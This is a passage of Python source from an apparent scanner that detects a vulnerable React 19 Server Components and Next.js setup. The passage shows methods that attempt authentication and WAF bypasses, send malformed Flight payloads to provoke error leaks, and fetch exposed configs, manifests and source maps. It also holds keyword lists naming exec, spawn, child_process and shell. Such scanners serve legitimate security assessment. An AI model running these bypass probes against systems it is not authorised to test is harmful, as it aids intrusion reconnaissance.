                    # Add the bypassed endpoint to found_endpoints
                    if bypass_result['best_bypass']:
                        found_endpoints.append({
                            'url': bypass_result['best_bypass']['url'],
                            'status': bypass_result['best_bypass']['status'],
                            'method': bypass_result['best_bypass']['method'],
                            'flight_protocol': bypass_result['best_bypass'].get('flight_protocol', False),
                            'streaming': False,
                            'markers': bypass_result['best_bypass'].get('flight_markers', []),
                            'auth_bypass': True,
                            'bypass_technique': bypass_result['best_bypass']['technique'],
                        })

            # Also try auth bypass on 400 status codes (may indicate RSC processing with auth issue)
            elif status_code == 400 and self.enable_auth_bypass:
                # First, check if there are Flight protocol markers in the 400 response
                is_rsc = False
                flight_markers_found = []

                if response.text:
                    for pattern, description in FLIGHT_PROTOCOL_PATTERNS.items():
                        if re.search(pattern, response.text):
                            is_rsc = True
                            flight_markers_found.append(description)

                if is_rsc:
                    # Already have RSC, add normally
                    found_endpoints.append({
                        'url': test_url,
                        'status': response.status_code,
                        'method': 'POST',
                        'flight_protocol': True,
                        'streaming': False,
                        'markers': flight_markers_found
                    })
                    self.log(f"RSC Flight protocol on 400: {test_url}", "FOUND")
                else:
                    # No Flight markers in 400 response - try auth bypasses
                    self.log(f"Auth bypass: {url} - {endpoint} returned 400 without RSC, trying bypasses...", "INFO")
                    auth_bypass_results['tested'] = True

                    bypass_result = self.try_auth_bypass_for_endpoint(url, endpoint)
                    auth_bypass_results['total_bypasses_attempted'] += bypass_result['total_attempts']

                    if bypass_result['successful_bypasses']:
                        auth_bypass_results['successful_bypass_count'] += len(bypass_result['successful_bypasses'])
                        auth_bypass_results['bypasses_found'].append({
                            'endpoint': endpoint,
                            'original_status': status_code,
                            'bypasses': bypass_result['successful_bypasses'],
                            'best_bypass': bypass_result['best_bypass'],
                            'flight_protocol': bypass_result['flight_protocol_on_bypass'],
                        })

                        if bypass_result['flight_protocol_on_bypass']:
                            auth_bypass_results['flight_protocol_on_bypass'] = True

                        if bypass_result['best_bypass']:
                            found_endpoints.append({
                                'url': bypass_result['best_bypass']['url'],
                                'status': bypass_result['best_bypass']['status'],
                                'method': bypass_result['best_bypass']['method'],
                                'flight_protocol': bypass_result['best_bypass'].get('flight_protocol', False),
                                'streaming': False,
                                'markers': bypass_result['best_bypass'].get('flight_markers', []),
                                'auth_bypass': True,
                                'bypass_technique': bypass_result['best_bypass']['technique'],
                            })

            # Normal response processing (200, 405, 500)
            elif status_code in [200, 405, 500]:
                is_rsc = False
                flight_markers_found = []
                streaming_detected = False

                if response.text:
                    for pattern, description in FLIGHT_PROTOCOL_PATTERNS.items():
                        if re.search(pattern, response.text):
                            is_rsc = True
                            flight_markers_found.append(description)

                # Check for streaming patterns
                content_type = response.headers.get('Content-Type', '')
                transfer_encoding = response.headers.get('Transfer-Encoding', '')

                if 'text/x-component' in content_type:
                    streaming_detected = True
                    flight_markers_found.append('RSC content-type (text/x-component)')
                if 'application/rsc+json' in content_type:
                    streaming_detected = True
                    flight_markers_found.append('RSC JSON content-type')
                if 'chunked' in transfer_encoding:
                    streaming_detected = True
                    flight_markers_found.append('Chunked transfer (streaming)')

                found_endpoints.append({
                    'url': test_url,
                    'status': response.status_code,
                    'method': 'POST',
                    'flight_protocol': is_rsc,
                    'streaming': streaming_detected,
                    'markers': flight_markers_found
                })

                if is_rsc:
                    self.log(f"RSC Flight protocol CONFIRMED: {test_url} - {', '.join(flight_markers_found[:3])}", "FOUND")
                elif streaming_detected:
                    self.log(f"RSC streaming detected: {test_url}", "FOUND")
                else:
                    self.log(f"Found endpoint: {test_url} (Status: {response.status_code})", "FOUND")

            # Also try GET for normal discovery
            response = self.make_request(test_url)
            if response and response.status_code in [200, 400, 405]:
                if not any(e['url'] == test_url for e in found_endpoints):
                    found_endpoints.append({
                        'url': test_url,
                        'status': response.status_code,
                        'method': 'GET',
                        'flight_protocol': False
                    })
                    self.log(f"Found RSC endpoint: {test_url} (Status: {response.status_code})", "FOUND")

        return found_endpoints, auth_bypass_results

    def detect_server_actions(self, url, response):
        """
        Detect Server Actions usage (Suggestion 2)
        Server Actions are a key attack vector in React 19
        """
        server_actions = {
            'detected': False,
            'indicators': [],
            'form_actions': [],
        }

        try:
            html_content = response.text

            # Check for Server Action patterns in HTML/JS
            action_patterns = {
                r'"use server"': 'use server directive',
                r"'use server'": 'use server directive (single quotes)',
                r'formAction\s*=': 'formAction attribute',
                r'action\s*=\s*["\']/_next': 'Next.js action attribute',
                r'__next_form_state': 'Next.js form state',
                r'x-action': 'x-action header reference',
                r'serverActions': 'serverActions config',
                r'experimental.*serverActions': 'experimental serverActions',
            }

            for pattern, description in action_patterns.items():
                if re.search(pattern, html_content, re.IGNORECASE):
                    server_actions['detected'] = True
                    server_actions['indicators'].append(description)

            # Look for form action URLs
            form_action_pattern = r'action\s*=\s*["\']([^"\']*(?:action|_next)[^"\']*)["\']'
            form_actions = re.findall(form_action_pattern, html_content)
            if form_actions:
                server_actions['form_actions'] = form_actions[:5]  # Limit to 5

            if server_actions['detected']:
                self.log(f"Server Actions detected: {', '.join(server_actions['indicators'][:3])}", "FOUND")

        except Exception as e:
            self.log(f"Error detecting server actions: {str(e)}", "WARN")

        return server_actions

    def check_package_json(self, url):
        """
        Check for exposed package.json or build artifacts (Suggestion 3)
        These can reveal exact vulnerable versions
        """
        version_info = {
            'found': False,
            'react_version': None,
            'next_version': None,
            'rsc_package_version': None,
            'source': None,
            'vulnerable': False,
        }

        # Endpoints that might expose version info
        package_endpoints = [
            '/package.json',
            '/.next/package.json',
            '/.next/BUILD_ID',
            '/.next/build-manifest.json',
            '/_next/static/chunks/webpack.js',
            '/manifest.json',
        ]

        for endpoint in package_endpoints:
            test_url = urljoin(url, endpoint)
            response = self.make_request(test_url)

            if not response or response.status_code != 200:
                continue

            try:
                content = response.text

                # Try to parse as JSON
                if endpoint.endswith('.json'):
                    try:
                        data = json.loads(content)
                        deps = data.get('dependencies', {})
                        dev_deps = data.get('devDependencies', {})
                        all_deps = {**deps, **dev_deps}

                        if 'react' in all_deps:
                            version_info['react_version'] = all_deps['react'].lstrip('^~')
                            version_info['found'] = True
                            version_info['source'] = endpoint

                        if 'next' in all_deps:
                            version_info['next_version'] = all_deps['next'].lstrip('^~')
                            version_info['found'] = True

                        for pkg in ['react-server-dom-webpack', 'react-server-dom-parcel', 'react-server-dom-turbopack']:
                            if pkg in all_deps:
                                version_info['rsc_package_version'] = all_deps[pkg].lstrip('^~')
                                version_info['found'] = True

                    except json.JSONDecodeError:
                        pass

                # Check for version patterns in JS files
                version_patterns = [
                    (r'react@(\d+\.\d+\.\d+)', 'react_version'),
                    (r'"react":\s*"(\d+\.\d+\.\d+)"', 'react_version'),
                    (r'next@(\d+\.\d+\.\d+)', 'next_version'),
                    (r'react-server-dom-\w+@(\d+\.\d+\.\d+)', 'rsc_package_version'),
                ]

                for pattern, key in version_patterns:
                    match = re.search(pattern, content)
                    if match and not version_info.get(key):
                        version_info[key] = match.group(1)
                        version_info['found'] = True
                        version_info['source'] = endpoint

            except Exception as e:
                self.log(f"Error checking {endpoint}: {str(e)}", "WARN")

            if version_info['found']:
                break

        # Check if detected versions are vulnerable
        if version_info['react_version']:
            if re.match(r'^19\.[0-2]\.', version_info['react_version']):
                version_info['vulnerable'] = True
                self.log(f"VULNERABLE React version found in {version_info['source']}: {version_info['react_version']}", "FOUND")

        return version_info

    def analyze_build_manifest(self, url):
        """
        Deeper JS bundle analysis using build manifests (Suggestion 6 & 7)
        """
        manifest_info = {
            'found': False,
            'chunks': [],
            'version_hints': [],
            'rsc_chunks': [],
        }

        manifest_endpoints = [
            '/_next/static/chunks/webpack.js',
            '/_buildManifest.js',
            '/_next/static/chunks/main.js',
            '/_next/static/chunks/app-pages-manifest.json',
        ]

        for endpoint in manifest_endpoints:
            test_url = urljoin(url, endpoint)
            response = self.make_request(test_url)

            if not response or response.status_code != 200:
                continue

            content = response.text
            manifest_info['found'] = True

            # Extract chunk references for deeper analysis
            chunk_pattern = r'static/chunks/([^"\']+\.js)'
            chunks = re.findall(chunk_pattern, content)
            manifest_info['chunks'].extend(chunks[:20])

            # Look for RSC-specific chunks
            rsc_patterns = [
                r'app-.*\.js',
                r'server-.*\.js',
                r'rsc-.*\.js',
                r'flight-.*\.js',
            ]

            for pattern in rsc_patterns:
                rsc_chunks = [c for c in chunks if re.match(pattern, c)]
                manifest_info['rsc_chunks'].extend(rsc_chunks)

            # Extract version hints from webpack runtime
            version_patterns = [
                r'@(\d+\.\d+\.\d+)',
                r'version["\']?\s*:\s*["\'](\d+\.\d+\.\d+)',
            ]

            for pattern in version_patterns:
                versions = re.findall(pattern, content)
                for v in versions:
                    if v.startswith('19.'):
                        manifest_info['version_hints'].append(v)

        if manifest_info['rsc_chunks']:
            self.log(f"Found {len(manifest_info['rsc_chunks'])} RSC-related chunks", "FOUND")

        return manifest_info

    def active_vulnerability_probe(self, url, endpoints):
        """
        Active probe for vulnerability confirmation (Suggestion 8)
        Sends safe RSC probe to confirm vulnerability without exploitation
        """
        probe_result = {
            'probed': False,
            'rsc_response': False,
            'flight_format': False,
            'error_reveals_rsc': False,
        }

        if not endpoints:
            return probe_result

        # Use the first found endpoint for probing
        target_endpoint = endpoints[0]['url'] if endpoints else urljoin(url, '/_next/rsc')

        # Safe probe - just tests if RSC deserializer is active
        probe_headers = {
            'Accept': 'text/x-component',
            'Content-Type': 'text/x-component',
            'RSC': '1',
            'Next-Router-State-Tree': '[]',
        }

        try:
            response = self.make_request(
                target_endpoint,
                method='POST',
                headers=probe_headers,
                data=''  # Empty body - safe probe
            )

            if response:
                probe_result['probed'] = True

                # Check response characteristics
                content_type = response.headers.get('Content-Type', '')
                if 'x-component' in content_type or 'rsc' in content_type.lower():
                    probe_result['rsc_response'] = True
                    self.log("Active probe: RSC content-type confirmed", "FOUND")

                # Check if response looks like Flight format
                if response.text:
                    if re.search(r'^\d+:', response.text) or response.text.startswith('['):
                        probe_result['flight_format'] = True
                        self.log("Active probe: Flight format response detected", "FOUND")

                    # Check for RSC-specific errors that reveal the component exists
                    error_patterns = [
                        'Server Component',
                        'RSC',
                        'Flight',
                        'createFromFetch',
                        'decodeReply',
                    ]
                    for pattern in error_patterns:
                        if pattern in response.text:
                            probe_result['error_reveals_rsc'] = True
                            break

        except Exception as e:
            self.log(f"Active probe error: {str(e)}", "WARN")

        return probe_result

    def test_waf_bypass(self, url):
        """
        Monitor for WAF bypass opportunities (Suggestion 9)
        Tests if WAF rules can be bypassed with encoding variations
        """
        bypass_results = {
            'tested': False,
            'potential_bypasses': [],
            'waf_inconsistent': False,
        }

        bypass_tests = [
            ('?_rsc=1', 'Standard RSC param'),
            ('?__rsc=1', 'Double underscore RSC'),
            ('?rsc=true', 'Boolean RSC param'),
            ('?RSC=1', 'Uppercase RSC'),
            ('?_Rsc=1', 'Mixed case RSC'),
            ('?%5Frsc=1', 'URL encoded underscore'),
        ]

        baseline_blocked = None

        for param, description in bypass_tests:
            test_url = url.rstrip('/') + param
            response = self.make_request(test_url)

            if not response:
                continue

            bypass_results['tested'] = True

            # Check if this request was blocked (403, captcha page, etc.)
            is_blocked = (
                response.status_code == 403 or
                'captcha' in response.text.lower() or
                'blocked' in response.text.lower() or
                'access denied' in response.text.lower()
            )

            if baseline_blocked is None:
                baseline_blocked = is_blocked
            elif is_blocked != baseline_blocked:
                # Inconsistent blocking = potential bypass
                bypass_results['waf_inconsistent'] = True
                if not is_blocked:
                    bypass_results['potential_bypasses'].append({
                        'param': param,
                        'description': description,
                        'status': response.status_code
                    })
                    self.log(f"Potential WAF bypass: {description}", "FOUND")

        return bypass_results

    # ============================================================
    # v2.15 NEW DETECTION METHODS (11 additional detection techniques)
    # ============================================================

    def analyze_server_reference_manifest(self, url):
        """
        #1: Analyze server-reference-manifest.json for RSC function mapping
        This file maps client component IDs to server function implementations
        HIGH PRIORITY - This is the exploitation blueprint
        """
        manifest_result = {
            'found': False,
            'function_count': 0,
            'exposed_functions': [],
            'dangerous_patterns': [],
            'source': None,
        }

        manifest_urls = [
            '/_next/static/server-reference-manifest.json',
            '/.next/server-reference-manifest.json',
            '/server-reference-manifest.json',
            '/_next/static/chunks/server-reference-manifest.json',
        ]

        for manifest_url in manifest_urls:
            test_url = urljoin(url, manifest_url)
            response = self.make_request(test_url)

            if not response or response.status_code != 200:
                continue

            try:
                manifest = json.loads(response.text)
                manifest_result['found'] = True
                manifest_result['source'] = manifest_url

                # Count and extract function references
                if isinstance(manifest, dict):
                    # Handle different manifest formats
                    chunks = manifest.get('chunks', {})
                    if chunks:
                        manifest_result['function_count'] = len(chunks)

                    # Extract exposed function IDs
                    for key in list(manifest.keys())[:10]:
                        if key not in ['chunks', 'version']:
                            manifest_result['exposed_functions'].append(key)

                    # Look for dangerous patterns in function data
                    manifest_str = json.dumps(manifest).lower()
                    dangerous_keywords = ['exec', 'spawn', 'child_process', 'fs.', 'require',
                                         'database', 'query', 'sql', 'eval', 'shell']
                    for keyword in dangerous_keywords:
                        if keyword in manifest_str:
                            manifest_result['dangerous_patterns'].append(keyword)

                self.log(f"Server reference manifest found: {manifest_url} ({manifest_result['function_count']} functions)", "FOUND")
                break

            except json.JSONDecodeError:
                continue

        return manifest_result

    def detect_client_server_boundary_violations(self, url, response):
        """
        #2: Detect improper client/server component boundaries
        Missing "use client" directives can allow unauthorized server function access
        HIGH PRIORITY
        """
        violations = {
            'detected': False,
            'missing_use_client': [],
            'missing_use_server': [],
            'boundary_issues': [],
        }

        try:
            html_content = response.text

            # Find JS files in components/pages/app directories
            js_file_pattern = r'src=["\']([^"\']*(?:components|pages|app)[^"\']*\.js[^"\']*)["\']'
            js_files = re.findall(js_file_pattern, html_content)

            # Check up to 5 component files for boundary directives
            for js_file in js_files[:5]:
                file_url = urljoin(url, js_file)
                file_response = self.make_request(file_url)

                if not file_response or file_response.status_code != 200:
                    continue

                file_content = file_response.text

                # Check if file has server-side patterns but no "use client"
                has_server_patterns = any(pattern in file_content for pattern in
                    ['useState', 'useEffect', 'onClick', 'onChange', 'addEventListener'])
                has_use_client = '"use client"' in file_content or "'use client'" in file_content
                has_use_server = '"use server"' in file_content or "'use server'" in file_content

                # Server patterns without "use client" is a potential issue
                if has_server_patterns and not has_use_client and not has_use_server:
                    violations['detected'] = True
                    violations['missing_use_client'].append({
                        'file': js_file,
                        'risk': 'Interactive component without boundary directive'
                    })

                # Mixed directives in same file
                if has_use_client and has_use_server:
                    violations['detected'] = True
                    violations['boundary_issues'].append({
                        'file': js_file,
                        'issue': 'Mixed client/server directives in same file'
                    })

            if violations['detected']:
                self.log(f"Client/server boundary issues found: {len(violations['missing_use_client'])} files", "FOUND")

        except Exception as e:
            self.log(f"Error checking boundaries: {str(e)}", "WARN")

        return violations

    def detect_dynamic_server_functions(self, url, response):
        """
        #3: Detect dynamically generated server functions which may bypass validation
        HIGH PRIORITY - Dynamic generation bypasses static analysis
        """
        dynamic_findings = {
            'detected': False,
            'patterns': [],
            'risk_level': 'none',
        }

        try:
            html_content = response.text

            # Patterns indicating dynamic server function generation
            dynamic_patterns = {
                r'dynamicFn\s*\(\s*function': 'Dynamic server function generation',
                r'eval\s*\([^)]*use server': 'Eval with server directive',
                r'Function\s*\([^)]*use server': 'Function constructor with server code',
                r'createServerFunction\s*\(': 'Custom server function factory',
                r'new\s+Function\s*\([^)]*action': 'Dynamic action creation',
                r'import\s*\([^)]*\.then[^)]*action': 'Dynamic import with action',
                r'async\s+\w+\s*=\s*\([^)]*\)\s*=>\s*\{[^}]*fetch[^}]*_next/rsc': 'Runtime RSC call generation',
                r'\.bind\s*\([^)]*action': 'Bound action function',
            }

            for pattern, description in dynamic_patterns.items():
                matches = re.findall(pattern, html_content, re.IGNORECASE)
                if matches:
                    dynamic_findings['detected'] = True
                    dynamic_findings['patterns'].append({
                        'type': description,
                        'count': len(matches)
                    })

            if dynamic_findings['detected']:
                dynamic_findings['risk_level'] = 'high' if len(dynamic_findings['patterns']) > 2 else 'medium'
                self.log(f"Dynamic server functions detected: {len(dynamic_findings['patterns'])} patterns", "FOUND")

        except Exception as e:
            self.log(f"Error detecting dynamic functions: {str(e)}", "WARN")

        return dynamic_findings

    def test_error_disclosure(self, url, endpoints):
        """
        #4: Send malformed RSC requests to check if errors leak sensitive info
        MEDIUM-HIGH PRIORITY - Errors often reveal configuration
        """
        disclosure = {
            'tested': False,
            'version_leaked': False,
            'config_leaked': False,
            'structure_leaked': False,
            'leaked_info': [],
        }

        if not endpoints:
            # Try default RSC endpoint
            target = urljoin(url, '/_next/rsc')
        else:
            target = endpoints[0]['url']

        # Malformed payloads to trigger informative errors
        malformed_payloads = [
            ('{"invalid": "json"', 'Invalid JSON structure'),
            ('{"$": "invalid"}', 'Invalid Flight format'),
            ('null', 'Null payload'),
            ('[1, 2, 3]', 'Raw array'),
            ('$L0', 'Incomplete lazy reference'),
            ('undefined', 'Undefined marker'),
        ]

        for payload, description in malformed_payloads:
            try:
                response = self.make_request(
                    target,
                    method='POST',
                    headers={
                        'Content-Type': 'text/x-component',
                        'RSC': '1'
                    },
                    data=payload
                )

                if not response:
                    continue

                disclosure['tested'] = True
                error_text = response.text.lower()

                # Check for version disclosure
                version_patterns = ['react@19', 'react 19', 'version 19', 'react-server-dom',
                                   'next@', '"next":', 'canary']
                for pattern in version_patterns:
                    if pattern in error_text:
                        disclosure['version_leaked'] = True
                        disclosure['leaked_info'].append({
                            'type': 'version',
                            'trigger': description,
                            'pattern': pattern
                        })
                        break

                # Check for config disclosure
                config_patterns = ['config', 'manifest', 'server function', 'serveractions',
                                  'experimental', 'webpack']
                for pattern in config_patterns:
                    if pattern in error_text:
                        disclosure['config_leaked'] = True
                        if not any(l.get('pattern') == pattern for l in disclosure['leaked_info']):
                            disclosure['leaked_info'].append({
                                'type': 'config',
                                'trigger': description,
                                'pattern': pattern
                            })
                        break

                # Check for structural disclosure
                structure_patterns = ['module', 'chunk', 'factory', '__webpack', 'bundle']
                for pattern in structure_patterns:
                    if pattern in error_text:
                        disclosure['structure_leaked'] = True
                        break

            except Exception as e:
                self.log(f"Error testing disclosure: {str(e)}", "WARN")

        if disclosure['version_leaked'] or disclosure['config_leaked']:
            self.log(f"Error disclosure found: version={disclosure['version_leaked']}, config={disclosure['config_leaked']}", "FOUND")

        return disclosure

    def analyze_webpack_module_boundaries(self, url):
        """
        #5: Analyze webpack chunks to identify RSC module boundaries and function references
        MEDIUM-HIGH PRIORITY - Reveals server function references
        """
        webpack_analysis = {
            'analyzed': False,
            'rsc_modules_found': 0,
            'server_function_refs': [],
            'module_ids': [],
            'suspicious_patterns': [],
        }

        webpack_urls = [
            '/_next/static/chunks/webpack.js',
            '/_next/static/chunks/main.js',
            '/_next/static/chunks/app/layout.js',
            '/_next/static/chunks/pages/_app.js',
        ]

        for webpack_url in webpack_urls:
            test_url = urljoin(url, webpack_url)
            response = self.make_request(test_url)

            if not response or response.status_code != 200:
                continue

            content = response.text
            webpack_analysis['analyzed'] = True

            # Find webpack module definitions
            module_patterns = re.findall(r'__webpack_modules__\[(\d+)\]', content)
            webpack_analysis['module_ids'].extend(module_patterns[:20])

            # Find server function references
            server_refs = re.findall(r'["\'](server::[^\'"]+)["\']', content)
            webpack_analysis['server_function_refs'].extend(server_refs[:10])

            # Count RSC-specific patterns
            rsc_patterns = ['useActionState', 'useFormState', 'useTransition', 'useOptimistic',
                          'startTransition', 'createServerAction']
            for pattern in rsc_patterns:
                if pattern in content:
                    webpack_analysis['rsc_modules_found'] += 1

            # Find suspicious patterns
            dangerous_patterns = re.findall(
                r'(eval\s*\(|Function\s*\(|require\s*\(["\']child_process|spawn\s*\()',
                content
            )
            webpack_analysis['suspicious_patterns'].extend(dangerous_patterns[:5])

        if webpack_analysis['server_function_refs']:
            self.log(f"Webpack analysis: {len(webpack_analysis['server_function_refs'])} server refs found", "FOUND")

        return webpack_analysis

    def detect_route_handlers(self, url):
        """
        #6: Detect Next.js route handlers that may expose RSC functionality
        MEDIUM PRIORITY - Custom handlers may have weaker validation
        """
        handlers = {
            'found': False,
            'endpoints': [],
            'rsc_wrappers': [],
        }

        # Route handler patterns to check
        handler_paths = [
            '/api/rsc',
            '/api/actions',
            '/api/functions',
            '/api/execute',
            '/api/invoke',
            '/api/call',
            '/api/run',
            '/api/revalidate',
            '/api/cache',
            '/api/webhook',
            '/api/data',
            '/api/query',
            '/api/graphql',
            '/api/trpc',
        ]

        for handler_path in handler_paths:
            test_url = urljoin(url, handler_path)
            response = self.make_request(
                test_url,
                method='POST',
                headers={'Content-Type': 'application/json'},
                data='{"test": true}'
            )

            if not response or response.status_code == 404:
                continue

            handlers['found'] = True
            response_text = response.text.lower()

            # Check if it uses RSC internally
            uses_rsc = any(marker in response_text for marker in
                         ['flight', 'rsc', 'react-server', 'serializable', 'action'])

            handlers['endpoints'].append({
                'path': handler_path,
                'status': response.status_code,
                'method': 'POST',
                'likely_uses_rsc': uses_rsc
            })

            if uses_rsc:
                handlers['rsc_wrappers'].append(handler_path)

        if handlers['rsc_wrappers']:
            self.log(f"Route handlers wrapping RSC: {len(handlers['rsc_wrappers'])} found", "FOUND")

        return handlers

    def detect_client_rsc_calls(self, url, response):
        """
        #7: Detect client-side JavaScript making RSC calls
        MEDIUM PRIORITY - Indicates improper separation of concerns
        """
        client_calls = {
            'detected': False,
            'patterns': [],
            'unsafe_fetches': [],
        }

        try:
            html_content = response.text

            # Patterns indicating unsafe client-side RSC calls
            unsafe_patterns = {
                r'fetch\s*\(\s*["\']/?_next/rsc': 'Direct RSC endpoint fetch',
                r'fetch\s*\([^)]*text/x-component': 'Flight protocol fetch from client',
                r'fetch\s*\([^)]*RSC["\']?\s*:\s*["\']?1': 'RSC header in client fetch',
                r'XMLHttpRequest[^}]*_next/rsc': 'XHR to RSC endpoint',
                r'axios[^}]*_next/rsc': 'Axios call to RSC',
                r'createFromFetch\s*\(': 'Flight deserialization on client',
                r'decodeReply\s*\(': 'Reply decoding on client',
                r'\$\s*\.\s*(?:ajax|post|get)[^}]*_next': 'jQuery call to Next.js endpoint',
            }

            for pattern, description in unsafe_patterns.items():
                matches = re.findall(pattern, html_content, re.IGNORECASE)
                if matches:
                    client_calls['detected'] = True
                    client_calls['patterns'].append({
                        'type': description,
                        'count': len(matches)
                    })

            # Find direct fetch calls to RSC endpoints
            fetch_pattern = r'fetch\s*\(\s*["\']([^"\']*(?:rsc|action|_next)[^"\']*)["\']'
            fetches = re.findall(fetch_pattern, html_content, re.IGNORECASE)
            client_calls['unsafe_fetches'] = fetches[:5]

            if client_calls['detected']:
                self.log(f"Client-side RSC calls detected: {len(client_calls['patterns'])} patterns", "FOUND")

        except Exception as e:
            self.log(f"Error detecting client RSC calls: {str(e)}", "WARN")

        return client_calls

    def analyze_source_maps(self, url, response):
        """
        #8: Check for exposed source maps that reveal source code and function names
        MEDIUM PRIORITY - Source maps expose internal structure
        """
        sourcemaps = {
            'exposed': False,
            'files_found': [],
            'rsc_sources': [],
            'server_directives_exposed': False,
        }

        try:
            # Find JS files from the page
            js_pattern = r'src=["\']([^"\']*\.js)["\']'
            js_files = re.findall(js_pattern, response.text)

            # Check for corresponding .map files
            for js_file in js_files[:10]:
                map_url = urljoin(url, js_file + '.map')
                map_response = self.make_request(map_url)

                if not map_response or map_response.status_code != 200:
                    continue

                try:
                    source_map = json.loads(map_response.text)
                    sourcemaps['exposed'] = True
                    sourcemaps['files_found'].append(js_file + '.map')

                    # Check for RSC-related sources
                    sources = source_map.get('sources', [])
                    for source in sources:
                        if any(x in source.lower() for x in ['server', 'action', 'rsc', 'api/']):
                            sourcemaps['rsc_sources'].append(source)

                    # Check for server directives in source content
                    source_content = source_map.get('sourcesContent', [])
                    for content in source_content:
                        if content and ('use server' in str(content)):
                            sourcemaps['server_directives_exposed'] = True
                            break

                except json.JSONDecodeError:
                    continue

            if sourcemaps['exposed']:
                self.log(f"Source maps exposed: {len(sourcemaps['files_found'])} files", "FOUND")

        except Exception as e:
            self.log(f"Error analyzing source maps: {str(e)}", "WARN")

        return sourcemaps

    def extract_build_forensics(self, url, response):
        """
        #9: Extract build timestamps and version info from artifacts
        MEDIUM PRIORITY - Helps estimate vulnerability window
        """
        forensics = {
            'extracted': False,
            'build_hashes': [],
            'timestamps': [],
            'next_version': None,
            'build_id': None,
        }

        try:
            html_content = response.text

            # Extract content hashes from chunk filenames
            hash_pattern = r'_next/static/chunks/([a-f0-9]{8,})'
            hashes = re.findall(hash_pattern, html_content)
            forensics['build_hashes'] = list(set(hashes))[:5]

            # Extract timestamps
            timestamp_pattern = r'(?:build|dist|static)/(\d{10,13})'
            timestamps = re.findall(timestamp_pattern, html_content)
            forensics['timestamps'] = timestamps[:3]

            # Try to get BUILD_ID
            build_id_url = urljoin(url, '/_next/BUILD_ID')
            build_response = self.make_request(build_id_url)
            if build_response and build_response.status_code == 200:
                forensics['build_id'] = build_response.text.strip()[:50]
                forensics['extracted'] = True

            # Try to extract Next.js version from chunks
            for js_url in ['/_next/static/chunks/main.js', '/_next/static/chunks/webpack.js']:
                js_response = self.make_request(urljoin(url, js_url))
                if js_response and js_response.status_code == 200:
                    version_match = re.search(r'"next":\s*"([0-9.]+)"', js_response.text)
                    if version_match:
                        forensics['next_version'] = version_match.group(1)
                        forensics['extracted'] = True
                        break

            if forensics['build_hashes']:
                forensics['extracted'] = True

        except Exception as e:
            self.log(f"Error extracting forensics: {str(e)}", "WARN")

        return forensics

    def detect_experimental_features(self, url):
        """
        #10: Detect experimental Next.js features which may have weaker security
        MEDIUM PRIORITY - Experimental features bypass validation
        """
        experimental = {
            'detected': False,
            'features': [],
            'config_exposed': False,
        }

        # Try to access config files
        config_urls = [
            '/next.config.js',
            '/next.config.mjs',
            '/.next/config.json',
            '/.next/required-server-files.json',
        ]

        for config_url in config_urls:
            test_url = urljoin(url, config_url)
            response = self.make_request(test_url)

            if not response or response.status_code != 200:
                continue

            content = response.text
            experimental['config_exposed'] = True

            # Look for experimental features
            experimental_patterns = {
                r'experimental\s*:\s*\{': 'experimental block',
                r'serverActions\s*:\s*true': 'serverActions enabled',
                r'serverComponentsExternalPackages': 'external packages config',
                r'dynamicIO\s*:\s*true': 'dynamicIO enabled',
                r'ppr\s*:\s*true': 'partial prerendering',
                r'instrumentationHook\s*:\s*true': 'instrumentation hook',
                r'serverMinification\s*:\s*false': 'server minification disabled',
                r'allowedOrigins': 'CORS bypass config',
            }

            for pattern, feature in experimental_patterns.items():
                if re.search(pattern, content, re.IGNORECASE):
                    experimental['detected'] = True
                    experimental['features'].append(feature)

        if experimental['detected']:
            self.log(f"Experimental features detected: {', '.join(experimental['features'][:3])}", "FOUND")

        return experimental

    def detect_indirect_rsc_invocation(self, url, response):
        """
        #11: Detect indirect RSC invocation through tRPC, GraphQL, webhooks
        MEDIUM PRIORITY - Alternative invocations may bypass validation
        """
        indirect = {
            'detected': False,
            'trpc': False,
            'graphql': False,
            'webhooks': False,
            'patterns': [],
        }

        try:
            html_content = response.text

            # tRPC + RSC patterns
            trpc_patterns = [
                r'trpc[^}]*rsc',
                r'createTRPCRouter[^}]*action',
                r'@trpc/server[^}]*use server',
                r'trpc\..*mutation',
            ]
            for pattern in trpc_patterns:
                if re.search(pattern, html_content, re.IGNORECASE):
                    indirect['detected'] = True
                    indirect['trpc'] = True
                    indirect['patterns'].append(f'tRPC: {pattern}')
                    break

            # GraphQL + RSC patterns
            graphql_patterns = [
                r'graphql[^}]*rsc',
                r'apollo[^}]*action',
                r'@apollo/client[^}]*use server',
                r'mutation[^}]*_next/rsc',
            ]
            for pattern in graphql_patterns:
                if re.search(pattern, html_content, re.IGNORECASE):
                    indirect['detected'] = True
                    indirect['graphql'] = True
                    indirect['patterns'].append(f'GraphQL: {pattern}')
                    break

            # Webhook patterns
            webhook_patterns = [
                r'/api/webhook[^}]*action',
                r'webhook[^}]*rsc',
                r'handleWebhook[^}]*use server',
            ]
            for pattern in webhook_patterns:
                if re.search(pattern, html_content, re.IGNORECASE):
                    indirect['detected'] = True
                    indirect['webhooks'] = True
                    indirect['patterns'].append(f'Webhook: {pattern}')
                    break

            if indirect['detected']:
                sources = []
                if indirect['trpc']: sources.append('tRPC')
                if indirect['graphql']: sources.append('GraphQL')
                if indirect['webhooks']: sources.append('Webhooks')
                self.log(f"Indirect RSC invocation via: {', '.join(sources)}", "FOUND")

        except Exception as e:
            self.log(f"Error detecting indirect invocation: {str(e)}", "WARN")

        return indirect

    # ============================================================
    # End of v2.15 new detection methods
    # ============================================================

    def calculate_confidence_score(self, js_findings, endpoints, header_indicators,
                                   server_actions, package_info, probe_result, waf_info,
                                   manifest_info=None, boundary_violations=None,
                                   dynamic_functions=None, error_disclosure=None,
                                   webpack_analysis=None, route_handlers=None,
                                   client_rsc_calls=None, sourcemaps=None,
                                   experimental=None, indirect=None,
                                   auth_bypass_results=None):
        """
        Calculate numerical confidence score (Suggestion 10)
        Returns score 0-100 and confidence level
        v2.18: Added auth bypass scoring factors
        """
        score = 0
        factors = []

        # Exact vulnerable version detected (+40)
        if js_findings.get('vulnerable_version'):
            score += 40
            factors.append(f"+40: Vulnerable version ({js_findings.get('react_version')})")
        elif package_info.get('vulnerable'):
            score += 40
            factors.append(f"+40: Vulnerable version in package.json ({package_info.get('react_version')})")

        # React 19.x detected (+20)
        elif js_findings.get('react_19_detected'):
            score += 20
            factors.append("+20: React 19.x detected")

        # RSC endpoint with Flight protocol (+25)
        flight_endpoints = [e for e in endpoints if e.get('flight_protocol')]
        if flight_endpoints:
            score += 25
            factors.append(f"+25: Flight protocol confirmed ({len(flight_endpoints)} endpoints)")
        # RSC endpoint responding (+10)
        elif endpoints:
            score += 10
            factors.append(f"+10: RSC endpoints responding ({len(endpoints)})")

        # Server Components enabled (+15)
